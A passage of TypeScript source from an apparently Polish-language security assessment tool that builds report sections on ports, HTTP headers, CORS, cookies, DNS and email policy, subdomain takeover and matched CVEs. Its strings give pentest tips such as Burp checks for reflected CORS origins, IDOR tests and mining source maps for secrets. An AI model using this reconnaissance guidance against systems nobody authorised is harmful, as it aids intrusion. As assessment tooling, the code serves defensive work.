        if (dbVers.length) tips.push(`• Bazy z wersją z bannera: ${dbVers.join(" · ")} — porównaj każdą wersję z progami CVE z sekcji Podatności; starą/nieaktualną gałąź oznacz jako osobne ustalenie EOL.`);
      }
      if (tips.length) add("🔎 Porty/usługi — co sprawdzić na celu", tips.join("\n"));
    }
    {
      const cmdHost = f.hostname || (f.ip && f.ip.includes(":") ? `[${f.ip}]` : f.ip || "<host>");
      const riskyCmdPorts = details.filter(p2 => ["critical", "high"].includes(portInfo(p2.port).risk)).slice(0, 8);
      if (riskyCmdPorts.length) add("🛠️ Komendy weryfikacji portów (nmap/curl/nc)", riskyCmdPorts.map(p2 => {
        const meta = portInfo(p2.port);
        const hint = PORT_COMMANDS[p2.port] || PORT_TEST_HINTS[meta.category] || PORT_TEST_HINTS["Inne"];
        return `${p2.port}/tcp · ${meta.service} (${PORT_RISK_LABEL[meta.risk]})\n   ${hint.replace(/\{port\}/g, String(p2.port)).replace(/\{host\}/g, cmdHost)}`;
      }).join("\n") + "\n\nUżyj tylko w zatwierdzonym zakresie; najpierw pasywne potwierdzenie banneru (-sV), dopiero potem skrypty NSE wskazane dla usługi.");
    }
    if (f.webUrls?.length) add("Adresy web na portach", f.webUrls.slice(0, 20).join("\n"));
    if (f.portActions?.length) add("Porty krytyczne/wysokie — lista akcji", f.portActions.slice(0, 25).join(", "));
    if (f.riskyServices?.length) add("🔴 Ryzykowne usługi", f.riskyServices.join(", "));
    if (f.openAdminPanels?.length) add("Panele administracyjne", f.openAdminPanels.join(", "));
  }

  const web: string[] = [];
  if (f.httpFinalUrl) web.push(`Final URL: ${f.httpFinalUrl}`);
  if (f.httpTitle) web.push(`Tytuł: ${f.httpTitle}`);
  if (f.serverHeader) web.push(`Serwer: ${f.serverHeader}${f.headerSource ? ` (źródło: ${f.headerSource})` : ""}`);
  if (f.poweredBy) web.push(`X-Powered-By: ${f.poweredBy}`);
  if (f.emailSecurity) web.push(`Ochrona e-mail (podsumowanie): ${f.emailSecurity}`);
  if (f.edgeProvider) web.push(`CDN / reverse proxy: ${f.edgeProvider}`);
  if (f.waf) web.push(`WAF (sygnał): ${f.waf}`);
  if (f.httpMethods?.length) web.push(`Metody HTTP: ${f.httpMethods.join(", ")}`);
  if (f.securityScore !== undefined) {
    const grade = securityGrade(f.securityScore);
    web.push(`Nagłówki bezpieczeństwa: ${f.securityScore}% · ${grade.grade} (${grade.label})${f.securityHeaderCount ? ` · ${(f.securityHeadersFound || []).length}/${f.securityHeaderCount}` : ""}`);
    if (f.securityHeadersFound?.length) web.push(`Wykryte nagłówki bezpieczeństwa: ${f.securityHeadersFound.slice(0, 15).join(", ")}`);
    if (f.securityHeadersMissing?.length) web.push(`Brakujące: ${f.securityHeadersMissing.slice(0, 10).join(", ")}`);
    {
      const headerTips: Array<[RegExp, string]> = [
        [/content-security-policy/i, "CSP: ogranicza źródła skryptów i iframe (ochrona przed XSS/clickjackingiem przez wstrzyknięty skrypt)"],
        [/strict-transport/i, "HSTS: wymusza HTTPS przy kolejnych wizytach (ochrona przed MITM/downgrade)"],
        [/x-frame|frame-ancestors/i, "X-Frame-Options / CSP frame-ancestors: blokuje osadzanie strony w iframe (clickjacking)"],
        [/x-content-type/i, "X-Content-Type-Options: nosniff — przeglądarka nie zgaduje typu zasobów (MIME sniffing)"],
        [/referrer/i, "Referrer-Policy: ogranicza wyciek pełnych URL-i (mogą zawierać tokeny) do obcych hostów"],
        [/permissions/i, "Permissions-Policy: wyłącza nieużywane API przeglądarki (geolokalizacja, kamera, mikrofon)"],
      ];
      for (const h of f.securityHeadersMissing || []) for (const [re, tip] of headerTips) if (re.test(h)) web.push(`Brak nagłówka ${h}: ${tip}`);
    }
    if (f.securityHeaderIssues?.length) web.push(`Uwagi: ${f.securityHeaderIssues.slice(0, 6).join(" · ")}`);
  }
  if (f.headerFindings?.length) web.push(`Ustalenia z nagłówków:\n${f.headerFindings.slice(0, 12).join("\n")}`);
  if (f.infoDisclosure?.length) web.push(`Nagłówki ujawniające informacje (${f.infoDisclosure.length}): ${f.infoDisclosure.slice(0, 10).join(" · ")}`);
  if (f.uncommonHeaders?.length) web.push(`Nietypowe/diagnostyczne nagłówki: ${f.uncommonHeaders.slice(0, 10).join(" · ")}`);
  if (f.corsIssues?.length) web.push(`⚠️ CORS (${f.corsIssues.length}):\n${f.corsIssues.slice(0, 8).join("\n")}\n→ Weryfikacja w Burp Repeaterze: dodaj/zmień Origin na obcy host testowy i sprawdź, czy ACAO odbija ten Origin przy Access-Control-Allow-Credentials: true (wtedy odczyt danych ofiary z przeglądarki jest możliwy).`);
  else if (f.corsEnabled) web.push("CORS: nagłówki CORS obecne — sprawdź w Repeaterze, czy Origin jest odbijany/whitelistowany zbyt szeroko.");
  if (f.cookieIssues?.length) web.push(`Cookies: ${f.cookieIssues.join(" · ")}`);
  { const setCookieKey = Object.keys(f.httpHeaders || {}).find(k => k.toLowerCase() === "set-cookie"); const cookieNames = setCookieKey ? uniq((f.httpHeaders![setCookieKey] || []).map(hv => hv.split("=")[0].trim()).filter(Boolean)) : []; if (cookieNames.length) web.push(`Nazwy cookies z odpowiedzi: ${cookieNames.slice(0, 15).join(", ")}`); }
  if (f.sriIssues?.length) web.push(`SRI: ⚠️ ${f.sriIssues.length} hostów bez integrity — ${f.sriIssues.slice(0, 10).join(", ")}`);
  if (f.mixedContent?.length) web.push(`Mixed content: ⚠️ ${f.mixedContent.length} — ${f.mixedContent.slice(0, 8).join(", ")}`);
  if (f.formFindings?.length) web.push(`Formularze:\n${f.formFindings.slice(0, 10).join("\n")}`);
  if (f.pageFindings?.length) web.push(`⚠️ Ryzyka / zależności frontendu:\n${f.pageFindings.slice(0, 12).join("\n")}`);
  if (f.passwordFormCacheIssue) web.push(`Cache a hasła: ⚠️ ${f.passwordFormCacheIssue}`);
  if (f.cacheControl) web.push(`Cache-Control: ${f.cacheControl}`);
  if (f.xRobotsTag) web.push(`X-Robots-Tag: ${f.xRobotsTag}`);
  if (f.reportingHeaders?.length) web.push(`Raportowanie: ${f.reportingHeaders.join(" · ")}`);
  if (f.charset || f.compression) web.push(`Kodowanie/kompresja: ${[f.charset && `charset ${f.charset}`, f.compression && f.compression].filter(Boolean).join(" · ")}`);
  const pi = f.pageInfo;
  if (pi) {
    const structure: string[] = [];
    if (pi.forms) structure.push(`${pi.forms} formularzy${pi.passwordForms ? ` (${pi.passwordForms} z hasłem)` : ""}`);
    if (pi.scripts) structure.push(`${pi.scripts} skryptów`);
    if (pi.iframes) structure.push(`${pi.iframes} iframe`);
    if (structure.length) web.push(`Struktura strony: ${structure.join(" · ")}`);
    if (pi.lang) web.push(`Język: ${pi.lang}`);
    if (pi.description) web.push(`Meta description: ${pi.description.slice(0, 220)}`);
    if (pi.keywords) web.push(`Meta keywords: ${pi.keywords.slice(0, 160)}`);
    if (pi.generator) web.push(`Meta generator: ${pi.generator}`);
    if (pi.viewport) web.push(`Viewport: ${pi.viewport}`);
    if (pi.theme) web.push(`Motyw/kolor: ${pi.theme}`);
    if (pi.ogTitle || pi.ogImage) web.push(`Open Graph: ${[pi.ogTitle && `title „${pi.ogTitle}”`, pi.ogImage && `image ${pi.ogImage}`].filter(Boolean).join(" · ")}`);
    if (pi.canonical) web.push(`Canonical: ${pi.canonical}`);
    if (pi.icon) web.push(`Favicon: ${pi.icon}`);
    if (pi.robots) web.push(`Meta robots: ${pi.robots}`);
    if (pi.comments.length) web.push(`Komentarze HTML (${pi.comments.length}): ${pi.comments.slice(0, 5).join(" | ")}`);
    if (pi.emails.length) web.push(`E-maile w HTML: ${pi.emails.slice(0, 10).join(", ")}`);
    if (pi.endpoints.length) web.push(`Endpointy/API z JS (${pi.endpoints.length}): ${pi.endpoints.slice(0, 12).join(", ")}`);
    if (pi.assets.length) web.push(`Zasoby JS/CSS: ${pi.assets.length}`);
    {
      const seenLib = new Set<string>(); const libs: string[] = [];
      for (const a of pi.assets || []) { const base = (a.split("/").pop() || a).split("?")[0].toLowerCase(); const m = base.match(/^([a-z][a-z0-9_-]*?)[-.]v?(\d+\.\d+(?:\.\d+)?)/); if (m && !seenLib.has(`${m[1]} ${m[2]}`)) { seenLib.add(`${m[1]} ${m[2]}`); libs.push(`${m[1]} ${m[2]}`); } }
      if (libs.length) web.push(`Biblioteki JS/CSS z wersją w nazwie pliku: ${libs.slice(0, 12).join(", ")} — stare wersje bibliotek (np. jQuery) to częste CVE; w Burp: Site map → ścieżki bibliotek, Intruder tylko z payloadem z PoC dla tej wersji.`);
    }
    if (pi.headings?.length) web.push(`Nagłówki H1–H3: ${pi.headings.slice(0, 8).join(" | ")}`);
    if (pi.jsonLdTypes?.length) web.push(`JSON-LD (typy): ${pi.jsonLdTypes.slice(0, 10).join(", ")}`);
    if (pi.metaAuthor) web.push(`Meta autor: ${pi.metaAuthor}`);
    if (pi.manifest) web.push(`Manifest: ${pi.manifest}`);
    if (pi.inputs) web.push(`Pola formularzy: ${pi.inputs}${pi.hiddenInputs?.length ? ` · ukryte: ${pi.hiddenInputs.slice(0, 12).join(", ")}` : ""}`);
    if (pi.inlineScripts || pi.eventHandlers) web.push(`Skrypty inline: ${pi.inlineScripts || 0} · handlery zdarzeń: ${pi.eventHandlers || 0}`);
    if (pi.externalScriptHosts?.length) web.push(`Hosty skryptów zewnętrznych: ${pi.externalScriptHosts.slice(0, 12).join(", ")}`);
    if (pi.sourceMaps?.length) web.push(`Source maps: ⚠️ ${pi.sourceMaps.length} — ${pi.sourceMaps.slice(0, 8).join(", ")}`);
    if (pi.metaRefresh) web.push(`Meta refresh: ${pi.metaRefresh}`);
    if (pi.params?.length) web.push(`Parametry (query/JS/formularze, ${pi.params.length}): ${pi.params.slice(0, 30).join(", ")}${pi.params.length > 30 ? " …" : ""}`);
    if (pi.jsFiles?.length) web.push(`Przeanalizowane pliki JS (${pi.jsFiles.length}, same-origin):\n${pi.jsFiles.map(j => `• ${j.url} — ${Math.round(j.bytes / 1024)} KB · endpointy: ${j.endpoints} · parametry: ${j.params} · sekrety: ${j.secrets}${j.libs.length ? ` · biblioteki: ${j.libs.join(", ")}` : ""}${j.sourceMaps.length ? ` · sourceMappingURL: ${j.sourceMaps.join(", ")}` : ""}`).join("\n")}`);
    if (pi.jsLibraries?.length) web.push(`Biblioteki JS z wersją (z treści plików): ${pi.jsLibraries.slice(0, 20).join(", ")}${pi.jsLibraries.length > 20 ? " …" : ""} — porównaj z NVD/OSV/Retire.js.`);
    if (pi.subpages?.length) web.push(`Przeanalizowane podstrony same-origin (${pi.subpages.length}):\n${pi.subpages.map(sp => `• ${sp.url}${sp.title ? ` — „${sp.title}”` : ""} · formularze: ${sp.forms}${sp.passwordForms ? ` (z hasłem: ${sp.passwordForms})` : ""} · pola: ${sp.inputs} · nowe endpointy: ${sp.endpoints}`).join("\n")}`);
  }
  if (f.exposures?.length) web.push(`🚨 Ujawnione wrażliwe ścieżki/pliki (${f.exposures.length}, walidacja treści — nie SPA fallback):\n${f.exposures.slice(0, 12).map(e => `• [${e.severity}] ${e.path} — ${e.title}\n  Dowód (zredagowany): ${e.evidence}\n  Dlaczego: ${e.why}\n  Akcja: ${e.action}`).join("\n")}${f.exposures.length > 12 ? `\n… +${f.exposures.length - 12} dalszych` : ""}`);
  if (f.htmlMetaExtra?.length) web.push(`Dodatkowe meta: ${f.htmlMetaExtra.slice(0, 10).join(" · ")}`);
  if (f.htmlSecrets?.length) web.push(`🔑 Potencjalne sekrety/tokeny w HTML (${f.htmlSecrets.length}, zredagowane):\n${f.htmlSecrets.slice(0, 10).join("\n")}${f.htmlSecrets.length > 10 ? "\n…" : ""}`);
  const versions = uniq((f.technologies || []).filter(t => t.version).map(t => `${t.name} ${t.version}`));
  if (versions.length) web.push(`Wersje aplikacji: ${versions.slice(0, 30).join(", ")}${versions.length > 30 ? " …" : ""}`);
  if (f.eolStatus?.length) {
    web.push(`End-of-Life / aktualność:\n${f.eolStatus.map(e => `${e.name} ${e.version}${e.cycle ? ` (cykl ${e.cycle})` : ""}: ${e.supported ? "✅ wspierany" : `🔴 EOL${e.eol ? ` od ${e.eol}` : ""}`}${e.days !== undefined && e.days >= 0 && !e.supported ? ` (za ${e.days} dni)` : ""}${e.latest ? ` · najnowsza ${e.latest}` : ""}`).join("\n")}`);
  }
  if (f.wpChecks?.length) {
    const stale = f.wpChecks.filter(c => c.outdated);
    web.push(`WordPress — komponenty (${f.wpChecks.length}, nieaktualne: ${stale.length}):\n${f.wpChecks.map(c => `${c.kind === "plugin" ? "wtyczka" : "motyw"} ${c.slug}: ${c.detected}${c.latest ? ` → ${c.latest}` : ""}${c.outdated ? " 🔴" : c.outdated === false ? " ✅" : ""}${c.lastUpdated ? ` · aktualizacja ${c.lastUpdated}` : ""}${c.tested ? ` · tested WP ${c.tested}` : ""}`).join("\n")}${stale.length ? "\n→ Nieaktualne wtyczki/motywy to częsty wektor wejścia. Sprawdź CVE w WPScan/NVD i zaktualizuj." : ""}`);
  }
  if (f.internalLinks?.length) web.push(`Linki wewnętrzne z HTML (${f.internalLinks.length}): ${f.internalLinks.slice(0, 15).join(", ")}${f.internalLinks.length > 15 ? " …" : ""}`);
  if (f.htmlEmails?.length && !pi?.emails?.length) web.push(`E-maile w HTML: ${f.htmlEmails.slice(0, 10).join(", ")}`);
  if (f.externalLinks?.length) {
    const hosts = uniq(f.externalLinks.map(link => { try { return new URL(link).hostname; } catch { return ""; } }).filter(Boolean));
    web.push(`Linki zewnętrzne: ${f.externalLinks.length} · hosty: ${hosts.slice(0, 15).join(", ")}`);
  }
  if (f.externalHosts?.length) web.push(`Zewnętrzne hosty linków (${f.externalHosts.length}): ${f.externalHosts.slice(0, 15).join(", ")}${f.externalHosts.length > 15 ? " …" : ""}`);
  if (f.pageInfo?.endpoints?.length) web.push("Pentester (endpointy/API): każdy endpoint z JS sprawdź w Burpie pod kątem autoryzacji (podmiana tokenu), IDOR (zmiana ID obiektu) i walidacją typów/argumentów — najpierw odczyt, zapis tylko w RoE.");
  if (f.pageInfo?.forms) web.push(`Pentester (formularze: ${f.pageInfo.forms}${f.pageInfo.passwordForms ? `, w tym ${f.pageInfo.passwordForms} z hasłem` : ""}): przy logowaniu/rejestracji sprawdź HTTPS, metodę POST, token CSRF, komunikaty błędów bez enumeracji kont oraz limity prób (lockout/rate-limit) — w Burp Intercept/Repeater.`);
  if (f.pageInfo?.sourceMaps?.length) web.push("Pentester (source maps): pobierz mapę z HTTP history, odtwórz strukturę modułów i przeszukaj źródła pod endpointy oraz sekrety (gitleaks) — source mapa to kod źródłowy ujawniony publicznie.");
  if (f.sriIssues?.length) web.push("Pentester (SRI): skrypty zewnętrzne bez integrity to ryzyko łańcucha dostaw — przy podmianie takiego skryptu przeglądarka wykona dowolny JS na stronie.");
  if (f.mixedContent?.length) web.push("Pentester (mixed content): zasoby HTTP na stronie HTTPS da się podmienić po drodze (MITM) — wskaż je właścicielowi jako priorytet migracji na HTTPS.");
  if (f.pageInfo?.externalScriptHosts?.length) web.push(`Pentester (zależności zewnętrzne: ${f.pageInfo.externalScriptHosts.slice(0, 6).join(", ")}): zweryfikuj, czy każdy host skryptów jest potrzebny i zaufany (inwentarz zależności zewnętrznych).`);
  if ((f.httpMethods || []).some(m => ["PUT", "DELETE", "TRACE", "CONNECT"].includes(m))) web.push(`Pentester (metody HTTP: ${(f.httpMethods || []).join(", ")}): ryzykowne metody sprawdź w Burp Repeaterze na spokojnym zasobie (OPTIONS jako odczyt; PUT/DELETE tylko w RoE) i porównaj ze statusem GET.`);
  if (f.cookieIssues?.length) web.push("Pentester (cookies): dla cookies sesyjnych sprawdź komplet flag Secure + HttpOnly + SameSite oraz rotację wartości po wylogowaniu/zalogowaniu (Burp: porównaj przed/po).");
  try { if (f.httpFinalUrl && f.hostname && new URL(f.httpFinalUrl).hostname !== f.hostname.toLowerCase()) web.push(`Pentester (przekierowanie między hostami): cel kończy na ${new URL(f.httpFinalUrl).hostname} zamiast ${f.hostname} — potwierdź, czy to oczekiwana migracja/CDN, i obejmij oba hosty zakresem Burpa.`); } catch {}
  if (f.pageInfo?.metaRefresh) web.push(`Pentester (meta refresh: ${f.pageInfo.metaRefresh}): sprawdź cel przekierowania — parametr url/next/return bywa podatny na open redirect (test w Burpie na własnych danych).`);
  if (f.httpRedirects?.length) web.push(`Łańcuch przekierowań HTTP: ${f.httpRedirects.join(" · ")} — każdy hop zweryfikuj jako oczekiwany cel (inaczej: możliwy open redirect / stara migracja).`);
  try { if (f.pageInfo?.canonical && f.hostname && new URL(f.pageInfo.canonical).hostname !== f.hostname.toLowerCase()) web.push(`Pentester (kanoniczny URL na innym hoście: ${f.pageInfo.canonical}): sprawdź spójność migracji/duplikacji treści i obejmij oba hosty zakresem.`); } catch {}
  add("Aplikacja webowa", web.join("\n"));

  const dns: string[] = [];
  if (f.nameservers?.length) dns.push(`NS: ${f.nameservers.join(", ")}`);  if (f.mxRecords?.length) dns.push(`MX: ${f.mxRecords.join("; ")}`);

  if (f.dnsProvider) dns.push(`DNS provider: ${f.dnsProvider}`);
  if (f.emailProviders?.length) dns.push(`E-mail: ${f.emailProviders.join(", ")}`);
  if (f.spfPolicy) dns.push(`SPF: ${f.spfPolicy}${f.spfLookupCount !== undefined ? ` (${f.spfLookupCount}/10 lookupów)` : ""}`);
  if (f.dmarcPolicy) dns.push(`DMARC: ${f.dmarcPolicy}`);
  if (f.caaChecked) dns.push(`CAA: ${f.caaRecords?.length ? f.caaRecords.join("; ") : "brak rekordu (każdy publiczny CA może wystawić certyfikat)"}`);
  if (f.mtaStsFound || f.bimiFound || f.dnssecOk !== undefined) dns.push(`E-mail/TLS: ${[f.mtaStsFound ? "MTA-STS ✅" : "", f.bimiFound ? "BIMI ✅" : "", f.dnssecOk === true ? "DNSSEC ✅" : f.dnssecOk === false ? "DNSSEC brak AD" : ""].filter(Boolean).join(" · ") || "—"}`);
  if (f.dkimSelectors?.length) dns.push(`DKIM: ${f.dkimSelectors.join(", ")}`);
  if (f.srvRecords?.length) dns.push(`SRV:\n${f.srvRecords.map(r => `${r.service} → ${r.target}:${r.port} (prio ${r.priority}, waga ${r.weight})`).join("\n")}`);
  if (f.httpsRecords?.length) dns.push(`HTTPS / SVCB: ${f.httpsRecords.slice(0, 6).join(" · ")}`);
  if (f.tlsaRecords?.length) dns.push(`TLSA: ${f.tlsaRecords.slice(0, 6).join(" · ")}`);
  if (f.wildcardDns) dns.push(`⚠️ Wildcard DNS: ${f.wildcardDns}`);
  if (f.takeoverDetails?.length) {
    const confirmed = f.takeoverDetails.filter(d => d.state === "confirmed");
    const dangling = f.takeoverDetails.filter(d => d.state === "dangling");
    const services = f.takeoverDetails.filter(d => d.state === "service");
    if (confirmed.length) dns.push(`🔴 Takeover POTWIERDZONY (${confirmed.length}):\n${confirmed.map(d => `${d.host}${d.cname ? ` → ${d.cname}` : ""}${d.service ? ` (${d.service})` : ""}${d.evidence ? ` · ${d.evidence}` : ""}`).join("\n")}`);
    if (dangling.length) dns.push(`🔴 Dangling CNAME (${dangling.length}):\n${dangling.map(d => `${d.host} → ${d.cname || "?"}${d.service ? ` (${d.service})` : ""}`).join("\n")}`);
    if (services.length) dns.push(`CNAME do usług hostingowych (${services.length}):\n${services.slice(0, 20).map(d => `${d.host} → ${d.cname} (${d.service})`).join("\n")}`);
    const nsDelegated = f.takeoverDetails.filter(d => (d.ns || []).length);
    if (nsDelegated.length) dns.push(`Delegacja NS:\n${nsDelegated.slice(0, 15).map(d => `${d.host} → ${(d.ns || []).join(", ")}`).join("\n")}`);
    if (f.subdomainGroups?.length) dns.push(`Grupowanie subdomen:\n${f.subdomainGroups.slice(0, 10).map(g => `${g.key}: ${g.hosts.length}`).join("\n")}`);
    if (f.nsProviderGroups?.length) dns.push(`Dostawcy NS:\n${f.nsProviderGroups.slice(0, 10).map(g => `${g.provider}: ${g.hosts.length}`).join("\n")}`);
  }
  if (f.subdomainRisk) dns.push(`Ryzyko subdomen: ${f.subdomainRisk.score}/100 · ${f.subdomainRisk.label}`);
  if (f.rpkiStatus) dns.push(`RPKI: ${f.rpkiStatus}${f.rpkiRoas?.length ? ` · ROA: ${f.rpkiRoas.join(", ")}` : ""}`);
  if (f.bgpVisibility6) dns.push(`BGP widoczność IPv6: ${f.bgpVisibility6.notSeeing}/${f.bgpVisibility6.fullTable} peerów nie widzi prefiksu`);
  if (f.bgpLgLatest) dns.push(`BGP ostatnia obserwacja LG: ${f.bgpLgLatest}`);
  if (f.entryPoints?.length) dns.push(`Punkty wejścia: ${f.entryPoints.slice(0, 40).join(", ")}`);
  if (f.commonSubdomains?.length) dns.push(`Subdomeny (common):\n${f.commonSubdomains.slice(0, 40).map(s => `${s.name}${s.ips?.length ? ` (${s.ips.join("/")})` : ""}${s.cname ? ` → ${s.cname}` : ""}${s.dangling ? " ⚠️ dangling" : ""}`).join("\n")}`);
  if (f.discoveredSubdomains?.length) dns.push(`Nazwy z CT/OSINT: ${f.discoveredSubdomains.length}${f.discoveredSubdomains.length ? `\n${f.discoveredSubdomains.slice(0, 40).join(", ")}${f.discoveredSubdomains.length > 40 ? " …" : ""}` : ""}`);
  if (f.wellKnown?.length) dns.push(`Well-known:\n${f.wellKnown.map(w => `${w.path}${w.status ? ` · ${w.status}` : ""}${w.detail ? ` · ${w.detail}` : ""}`).join("\n")}`);
  if (f.robotsDisallow?.length) dns.push(`robots.txt Disallow: ${f.robotsDisallow.slice(0, 30).join(", ")}`);
  if (f.sitemaps?.length) dns.push(`Sitemap: ${f.sitemaps.slice(0, 8).join(", ")}`);
  if (f.securityTxt?.length) dns.push(`security.txt: ${f.securityTxt.slice(0, 5).join(", ")}`);
  if (f.zoneTransfer?.length) dns.push(`🔴 AXFR: ${f.zoneTransfer.length} rekordów — ${f.zoneTransfer.slice(0, 15).join(", ")}${f.zoneTransfer.length > 15 ? " …" : ""}`);
  if (f.certCount !== undefined) dns.push(`Certyfikaty CT: ${f.certCount}${f.certExpired ? ` · wygasłe: ${f.certExpired}` : ""}${f.certWildcard ? ` · wildcard: ${f.certWildcard}` : ""}`);
  if (f.certIssuers?.length) dns.push(`Wystawcy certyfikatów w CT: ${f.certIssuers.slice(0, 8).join(", ")}`);
  if (f.takeoverVerified?.length) dns.push(`Weryfikacja takeover (dowody): ${f.takeoverVerified.map(t => `${t.host}${t.service ? ` (${t.service})` : ""}: ${t.evidence}`).join(" · ")}`);
  if (f.tlsLatest) dns.push(`TLS: ${[f.tlsLatest.commonName && `CN ${f.tlsLatest.commonName}`, f.tlsLatest.issuer && `wystawca ${f.tlsLatest.issuer}`, f.tlsLatest.notBefore && `od ${f.tlsLatest.notBefore}`, f.tlsLatest.notAfter && `do ${f.tlsLatest.notAfter}`, f.tlsLatest.names?.length ? `SAN: ${f.tlsLatest.names.slice(0, 8).join(", ")}` : ""].filter(Boolean).join(" · ")}`);
  if (f.tlsLatest?.notAfter) { const tlsDays = Math.ceil((new Date(f.tlsLatest.notAfter).getTime() - Date.now()) / 864e5); if (Number.isFinite(tlsDays)) dns.push(tlsDays < 0 ? `⚠️ Certyfikat TLS wygasł ${-tlsDays} dni temu` : `Certyfikat TLS wygasa za ${tlsDays} dni`); }
  if (f.dmarcPolicy === "brak") dns.push("DMARC w praktyce: brak rekordu _dmarc — domena nie publikuje polityki, więc odbiorcy nie mają wytycznych dla SPF/DKIM, a podszywanie się pod domenę jest znacznie łatwiejsze. Dodaj rekord (start: p=none z rua, potem quarantine/reject).");
  else if (f.dmarcTestMode || (f.dmarcPolicy && /^none/i.test(f.dmarcPolicy))) dns.push("DMARC w praktyce: p=none albo tryb testowy t=y tylko raportuje i niczego nie blokuje — fałszywe wiadomości z Twojej domeny przejdą; po analizie raportów rua przejdź do p=quarantine, potem p=reject.");
  if (f.spfPolicy === "brak") dns.push("SPF w praktyce: brak rekordu SPF — odbiorcy nie mają listy dozwolonych źródeł; opublikuj TXT z pełną listą wysyłających i zakończeniem -all (na czas wdrożenia ~all).");
  if (spfPolicyPermissive(f.spfPolicy)) dns.push(`SPF w praktyce: ${f.spfPolicy} — źródła spoza listy nie są odrzucane (dla +all/?all lub braku mechanizmu all każdy może podszyć się pod domenę); po inwentaryzacji źródeł poczty zakończ rekord mechanizmem -all albo ~all.`);
  if (f.caaChecked && !f.caaRecords?.length) dns.push("CAA w praktyce: brak rekordu CAA — każdy publiczny urząd certyfikacji może wystawić certyfikat dla tej domeny (ryzyko nieautoryzowanego wystawienia). Dodaj issue/issuewild dla zaufanych CA oraz iodef.");
  else if (f.caaRecords?.length && !f.caaRecords.some(r => /\bissue(?:wild)?\b/i.test(r))) dns.push("CAA w praktyce: rekord zawiera tylko tagi informacyjne (np. iodef) — bez issue/issuewild nie ogranicza, kto może wystawić certyfikat. Dodaj wpisy issue dla zaufanych CA.");
  if (f.dnssecOk === false) dns.push("DNSSEC w praktyce: resolverzy nie widzą potwierdzenia AD — odpowiedzi DNS są słabiej chronione przed podmianą po drodze; podpisz strefę i sprawdź łańcuch zaufania.");
  if (f.saasServices?.length) dns.push(`Usługi SaaS zweryfikowane przez TXT (sprawdź, czy domena powinna je wskazywać): ${f.saasServices.join(", ")}`);
  if (f.certCount !== undefined) dns.push("CT w praktyce: stare i wygasłe certyfikaty zdradzają historyczne hosty — zestaw SAN-y z bieżącą infrastrukturą i usuń zapomniane subdomeny z DNS.");
  if ((f.spfLookupCount || 0) > 10) dns.push("SPF w praktyce: powyżej 10 lookupów DNS odbiorcy zwracają błąd sprawdzania (permerror) i SPF przestaje działać — uprość rekord (mniej include/redirect, spłaszcz listy).");
  if (f.soaRecord) dns.push(`SOA: ${f.soaRecord}`);
  if (f.caaRecords?.length) dns.push(`CAA (kto może wydawać certyfikaty dla domeny): ${f.caaRecords.join("; ")}`);
  if (f.dnssecRecords?.length) dns.push(`DS/DNSKEY: ${f.dnssecRecords.join("; ")}`);
  if (f.dmarcInherited) dns.push("DMARC dziedziczony: ten host nie ma własnego wpisu _dmarc — obowiązuje polityka domeny organizacyjnej (sp/np z rekordu nadrzędnego).");
  if (f.mxRecords?.length) dns.push("MX w praktyce: kolejność priorytetów decyduje, który serwer odbiera pocztę przy awarii głównego — zapomniane/tanie hosty MX bywają celem przejęcia subdomeny albo cichego przechowywania poczty.");
  if (f.mainCname) dns.push(`CNAME celu: ${f.mainCname} — cel wskazuje inną nazwę (hosting/CDN); własność i usługi docelowego hosta zweryfikuj osobno (OSINT/reverse IP).`);
  if (f.dmarcSp) dns.push(`DMARC sp=: polityka dla subdomen tego hosta to ${f.dmarcSp} (z rekordu DMARC) — sprawdź spójność z p= dla domeny głównej.`);
  if (dns.length) add("DNS, subdomeny i TLS", dns.join("\n"));

  const vulns: string[] = [];
  if (f.cpeCveCount) vulns.push(`CVE dopasowane po CPE/wersji: ${f.cpeCveCount}`);
  if (f.epssMax !== undefined) vulns.push(`EPSS (prawdopodobieństwo eksploatacji w 30 dni): max ${(f.epssMax * 100).toFixed(2)}%${f.epssCve ? ` dla ${f.epssCve}` : ""} — to priorytet ryzyka, nie dowód podatności; skoreluj z CVSS/KEV i potwierdzoną wersją.`);
  if (f.cpes?.length) vulns.push(`CPE: ${f.cpes.slice(0, 15).join(", ")}${f.cpes.length > 15 ? " …" : ""}`);
  if (f.cveDetails?.length) {
    const top = [...f.cveDetails].sort((a, b) => (b.kev ? 1 : 0) - (a.kev ? 1 : 0) || (b.cvss || 0) - (a.cvss || 0) || (b.epss || 0) - (a.epss || 0));
    vulns.push(`CVE (top ${Math.min(top.length, 20)}):\n${top.slice(0, 20).map(c => { const hasPoc = (c.refs || []).some(r => isDirectExploitRef(r)) || (f.exploitPoCs?.[c.id.toUpperCase()]?.length || 0) > 0; return `${esc(c.id)}${c.kev ? ` 🔥KEV${c.kevDue ? `(due ${esc(c.kevDue.slice(0, 10))})` : ""}` : ""}${c.cvss ? ` · CVSS ${c.cvss}` : ""}${c.severity ? ` (${c.severity})` : ""}${c.cvssVector ? ` [${esc(c.cvssVector)}]` : ""}${c.epss !== undefined ? ` · EPSS ${(c.epss * 100).toFixed(1)}%${c.percentile !== undefined ? ` (p${(c.percentile * 100).toFixed(0)})` : ""}` : ""}${c.cwe ? ` · ${esc(c.cwe)}` : ""}${c.published ? ` · ${esc(c.published.slice(0, 10))} (wiek ${cveAge(c.published)})` : ""}${c.affected?.length ? ` · podatne: ${esc(c.affected.slice(0, 2).join("; "))}` : ""} · PoC: ${hasPoc ? "TAK (zweryfikowany poniżej)" : "brak bezpośredniego PoC"}${c.title ? ` · ${esc(c.title.slice(0, 120))}` : ""}`; }).join("\n")}`);
    const descLines = top.slice(0, 5).filter(c => c.description).map(c => `${esc(c.id)}: ${esc((c.description || "").slice(0, 220))}`);
    if (descLines.length) vulns.push(`\n📝 Opisy CVE (skrót, NVD/CIRCL):\n${descLines.join("\n")}`);
    const classify = (c: CveMeta) => { const sv = (c.severity || "").toUpperCase(); if (sv.includes("CRIT") || (c.cvss || 0) >= 9) return "critical"; if (sv.includes("HIGH") || (c.cvss || 0) >= 7) return "high"; if (sv.includes("MED") || (c.cvss || 0) >= 4) return "medium"; if (sv.includes("LOW")) return "low"; return "info"; };
    const dist = ["critical", "high", "medium", "low", "info"].map(lvl => ({ lvl, n: top.filter(c => classify(c) === lvl).length })).filter(d => d.n);
    if (dist.length) vulns.push(`\n📊 Rozkład severity (top ${Math.min(top.length, 20)} CVE): ${dist.map(d => `${d.lvl}: ${d.n}`).join(" · ")}`);
